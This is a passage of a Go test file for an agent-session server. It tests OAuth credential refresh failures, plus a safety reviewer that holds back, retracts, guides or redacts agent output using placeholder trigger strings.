	if delStatus != 200 {
		t.Fatalf("delete ephemeral vault failed: %d", delStatus)
	}
	delCbStatus, _, delCbRaw := httpMethodRaw(t, "POST", st.srv.URL+"/v1/oauth/callback", "", map[string]string{"Content-Type": "application/json"}, []byte(fmt.Sprintf(`{"state":%q,"code":"code_deleted_vault"}`, delAuthU.Query().Get("state"))))
	if delCbStatus != 400 || !strings.Contains(delCbRaw, "target vault no longer exists") {
		t.Fatalf("expected 400 'target vault no longer exists' on POST JSON callback for deleted vault, got %d: %s", delCbStatus, delCbRaw)
	}

	// Concurrent transient 5xx failure must cause stampede waiter(s) to receive an error (502), never the stale expired token.
	// Seed jsonCredID with already-expired expires_at and unreachable token endpoint for transient 502 stampede test.
	_, _ = st.db.Exec(`UPDATE vault_credentials SET public_auth_json = JSON_SET(public_auth_json, '$.expires_at', '2020-01-01T00:00:00Z', '$.refresh.token_endpoint', 'http://127.0.0.1:1/unreachable') WHERE credential_id = ?`, jsonCredID)
	var swg sync.WaitGroup
	errs := make([]error, 2)
	toks := make([]string, 2)
	for i := 0; i < 2; i++ {
		swg.Add(1)
		go func(idx int) {
			defer swg.Done()
			_, tok, rErr := vs.RefreshMCPOAuthCredential(ctx, "grp_oauth", vaultID, jsonCredID, false)
			toks[idx] = tok
			errs[idx] = rErr
		}(i)
	}
	swg.Wait()
	for i := 0; i < 2; i++ {
		if errs[i] == nil || toks[i] != "" {
			t.Fatalf("expected transient failure error and empty token for concurrent caller %d, got tok=%q err=%v", i, toks[i], errs[i])
		}
	}

	// Verify explicit refresh HTTP status (400 when permanent failure/needs_reauth) and StartOAuthRefreshLoop / Close lifecycle.
	if failRefreshStatus, _, failRefreshBody := httpMethodRaw(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials/"+credID+"/refresh", key, nil, []byte(`{}`)); failRefreshStatus != 400 {
		t.Fatalf("expected 400 on POST .../refresh after needs_reauth, got %d: %s", failRefreshStatus, failRefreshBody)
	}
	vs.StartOAuthRefreshLoop(ctx, 20*time.Millisecond)
	time.Sleep(50 * time.Millisecond)
	vs.Close()
}

func TestG8GapClosureSafetyRetractTurnAndPreviewSuppression(t *testing.T) {
	ctx := context.Background()
	st := newTestStack(t, nil)
	key, envID, agID := seedGroupAndEnvAgent(t, st, "grp_safety_retract", "safety@example.com", "fake-model", "")

	// 1. Trailing agent.message suppression in ReadTail/ListEvents before non-agent.message closure.
	_, _, sHoldObj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": envID,
	})
	holdID := sHoldObj["id"].(string)
	holdRef := contracts.ThreadRef{SessionID: holdID, ThreadID: contracts.MainThreadID}
	wHold := st.sl.Bind(holdRef, nil)
	if _, err := wHold.Append(ctx, []contracts.NewEvent{{Type: "session.status_running", Body: contracts.RawJSON(`{}`)}}, contracts.AppendOptions{}); err != nil {
		t.Fatal(err)
	}
	if _, err := wHold.AppendContext(ctx, 0, []contracts.NewEvent{{
		Type:    "agent.message",
		Affects: "context",
		Body:    contracts.RawJSON(`{"record":{"message_id":"msg-trailing-1","turn_id":"t1","message":{"role":"assistant","content":[{"type":"text","text":"draft-unclosed"}]}}}`),
	}}); err != nil {
		t.Fatal(err)
	}
	// While trailing agent.message is last in log, ListEvents holds it back!
	_, _, heldPage, heldRaw := httpJSON(t, "GET", st.srv.URL+"/v1/sessions/"+holdID+"/events", key, nil, nil)
	if strings.Contains(heldRaw, "draft-unclosed") {
		t.Fatalf("expected trailing agent.message suppressed before closure, got: %v (%s)", heldPage, heldRaw)
	}
	if _, err := wHold.Append(ctx, []contracts.NewEvent{{Type: "session.status_idle", Body: contracts.RawJSON(`{"stop_reason":{"type":"end_turn"}}`)}}, contracts.AppendOptions{}); err != nil {
		t.Fatal(err)
	}
	_, _, releasedPage, releasedRaw := httpJSON(t, "GET", st.srv.URL+"/v1/sessions/"+holdID+"/events", key, nil, nil)
	if !strings.Contains(releasedRaw, "draft-unclosed") {
		t.Fatalf("expected trailing agent.message released after session.status_idle, got: %v (%s)", releasedPage, releasedRaw)
	}

	// 2. Preview suppression when SafetyReviewer == nil (passes through) vs != nil (suppressed).
	_, _, passSess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": envID,
	})
	passID := passSess["id"].(string)
	_, _, _, _ = httpJSON(t, "POST", st.srv.URL+"/v1/sessions/"+passID+"/events", key, nil, map[string]any{
		"events": []map[string]any{{"type": "user.message", "content": []map[string]any{{"type": "text", "text": "hello safe world"}}}},
	})
	waitTurnCompleted(t, st, key, passID)
	passPrevs, pErr := st.previews.Read(ctx, passID, contracts.PreviewReadOptions{})
	if pErr != nil || passPrevs == nil || len(passPrevs.Entries) == 0 {
		t.Fatalf("expected raw previews buffered when SafetyReviewer == nil, got %+v err=%v", passPrevs, pErr)
	}
	_, _, evNoRev, rawNoRev := httpJSON(t, "GET", st.srv.URL+"/v1/sessions/"+passID+"/events", key, nil, nil)
	if len(evNoRev["data"].([]any)) == 0 {
		t.Fatalf("expected events without reviewer: %s", rawNoRev)
	}

	// 3. VerdictGuide -> agent.thread_context_replaced(retract-turn, output-guide-retry) hides retracted text & keeps guided text.
	st.cp.Policy = &policy.Engine{
		SafetyReviewer: policy.SafetyReviewerFunc(func(_ context.Context, req policy.SafetyReviewRequest) (*policy.SafetyReviewDecision, error) {
			if req.Stage == "stream_output" && strings.Contains(req.Content, "guide-me-trigger") {
				return &policy.SafetyReviewDecision{
					Verdict:     policy.VerdictGuide,
					Guidance:    "safe-guided-response",
					Replacement: "safe-guided-response",
					Reason:      "needs_tone_adjustment",
				}, nil
			}
			if req.Stage == "stream_output" && strings.Contains(req.Content, "block-me-trigger") {
				return &policy.SafetyReviewDecision{
					Verdict: policy.VerdictBlock,
					Reason:  "policy_violation",
				}, nil
			}
			return &policy.SafetyReviewDecision{Verdict: policy.VerdictPass}, nil
		}),
	}

	_, _, gSess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": envID,
	})
	gID := gSess["id"].(string)
	_, _, _, _ = httpJSON(t, "POST", st.srv.URL+"/v1/sessions/"+gID+"/events", key, nil, map[string]any{
		"events": []map[string]any{{"type": "user.message", "content": []map[string]any{{"type": "text", "text": "[directive:echo guide-me-trigger]"}}}},
	})
	waitTurnCompleted(t, st, key, gID)

	// Previews must have been suppressed while SafetyReviewer != nil.
	gPrevs, gPErr := st.previews.Read(ctx, gID, contracts.PreviewReadOptions{})
	if gPErr != nil || (gPrevs != nil && len(gPrevs.Entries) != 0) {
		t.Fatalf("expected 0 raw previews buffered when SafetyReviewer active, got %+v err=%v", gPrevs, gPErr)
	}

	_, _, _, gEvRaw := httpJSON(t, "GET", st.srv.URL+"/v1/sessions/"+gID+"/events", key, nil, nil)
	if strings.Contains(gEvRaw, "guide-me-trigger") && strings.Contains(gEvRaw, `"agent.message"`) {
		// Note user.message echoes prompt text `[directive:echo guide-me-trigger]`, verify agent.message projection does NOT contain it!
		var page struct {
			Data []map[string]any `json:"data"`
		}
		_ = json.Unmarshal([]byte(gEvRaw), &page)
		for _, ev := range page.Data {
			if ev["type"] == "agent.message" {
				eb, _ := json.Marshal(ev)
				if strings.Contains(string(eb), "guide-me-trigger") {
					t.Fatalf("retracted agent.message content leaked in projection: %s", string(eb))
				}
			}
		}
	}
	if !strings.Contains(gEvRaw, "safe-guided-response") {
		t.Fatalf("expected guided replacement response in projected events, got: %s", gEvRaw)
	}
	var retractCnt int
	_ = st.db.QueryRow(`SELECT COUNT(*) FROM events WHERE session_id = ? AND type = 'agent.thread_context_replaced'`, gID).Scan(&retractCnt)
	if retractCnt == 0 {
		t.Fatalf("expected agent.thread_context_replaced persisted in events for VerdictGuide")
	}
	assertHeadMatchesRebuild(t, st, contracts.ThreadRef{SessionID: gID, ThreadID: contracts.MainThreadID})

	// 4. VerdictBlock -> output-final-recall + {"type":"redacted"} + closing stop_reason {"type":"refusal"}.
	_, _, bSess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": envID,
	})
	bID := bSess["id"].(string)
	_, _, _, _ = httpJSON(t, "POST", st.srv.URL+"/v1/sessions/"+bID+"/events", key, nil, map[string]any{
		"events": []map[string]any{{"type": "user.message", "content": []map[string]any{{"type": "text", "text": "[directive:echo block-me-trigger]"}}}},
	})
	waitTurnCompleted(t, st, key, bID)

	_, _, _, bEvRaw := httpJSON(t, "GET", st.srv.URL+"/v1/sessions/"+bID+"/events", key, nil, nil)
	if !strings.Contains(bEvRaw, `"type":"redacted"`) || !strings.Contains(bEvRaw, `"type":"refusal"`) {
		t.Fatalf("expected redacted block + refusal stop_reason on VerdictBlock, got: %s", bEvRaw)
	}
	var bPage struct {
		Data []map[string]any `json:"data"`
	}
	_ = json.Unmarshal([]byte(bEvRaw), &bPage)
	for _, ev := range bPage.Data {
		if ev["type"] == "agent.message" {
			eb, _ := json.Marshal(ev)
			if strings.Contains(string(eb), "block-me-trigger") {
				t.Fatalf("blocked agent.message leaked in projection: %s", string(eb))
			}
		}
	}
	assertHeadMatchesRebuild(t, st, contracts.ThreadRef{SessionID: bID, ThreadID: contracts.MainThreadID})

	// 5. Direct ReviewOutputBatch flat agent.message check (ensures id/msg_id extracted and retract-turn emitted).
	flatOut, flatErr := policy.ReviewOutputBatch(ctx, st.cp.Policy.SafetyReviewer, "grp_safety_retract", bID, []contracts.NewEvent{{
		Type: "agent.message",
		Body: contracts.RawJSON(`{"id":"msg_flat_1","turn_id":"t_flat","content":[{"type":"text","text":"block-me-trigger"}]}`),
	}})
	if flatErr != nil || flatOut.Verdict != policy.VerdictBlock || len(flatOut.Events) != 2 ||
		flatOut.Events[0].Type != "agent.message" || flatOut.Events[1].Type != "agent.thread_context_replaced" {
		t.Fatalf("expected flat agent.message VerdictBlock redacted + retract-turn, got out=%+v err=%v", flatOut, flatErr)
	}
	if !strings.Contains(string(flatOut.Events[1].Body), `"msg_flat_1"`) || !strings.Contains(string(flatOut.Events[1].Body), `"output-final-recall"`) {
		t.Fatalf("expected flat message id deleted + output-final-recall, got: %s", string(flatOut.Events[1].Body))
	}
	_ = errors.New
}

func waitTurnCompleted(t *testing.T, st *testStack, key, sessID string) {
	t.Helper()
	deadline := time.Now().Add(8 * time.Second)
	for time.Now().Before(deadline) {
		h, err := st.es.Head(context.Background(), contracts.ThreadRef{SessionID: sessID, ThreadID: contracts.MainThreadID})
		if err == nil && h.Status == contracts.ThreadStatusIdle && h.WakeAt == nil && h.SettledSeq > 0 {
			return
		}
		time.Sleep(35 * time.Millisecond)
	}
	waitSessionStatus(t, st, key, sessID, "idle")
}
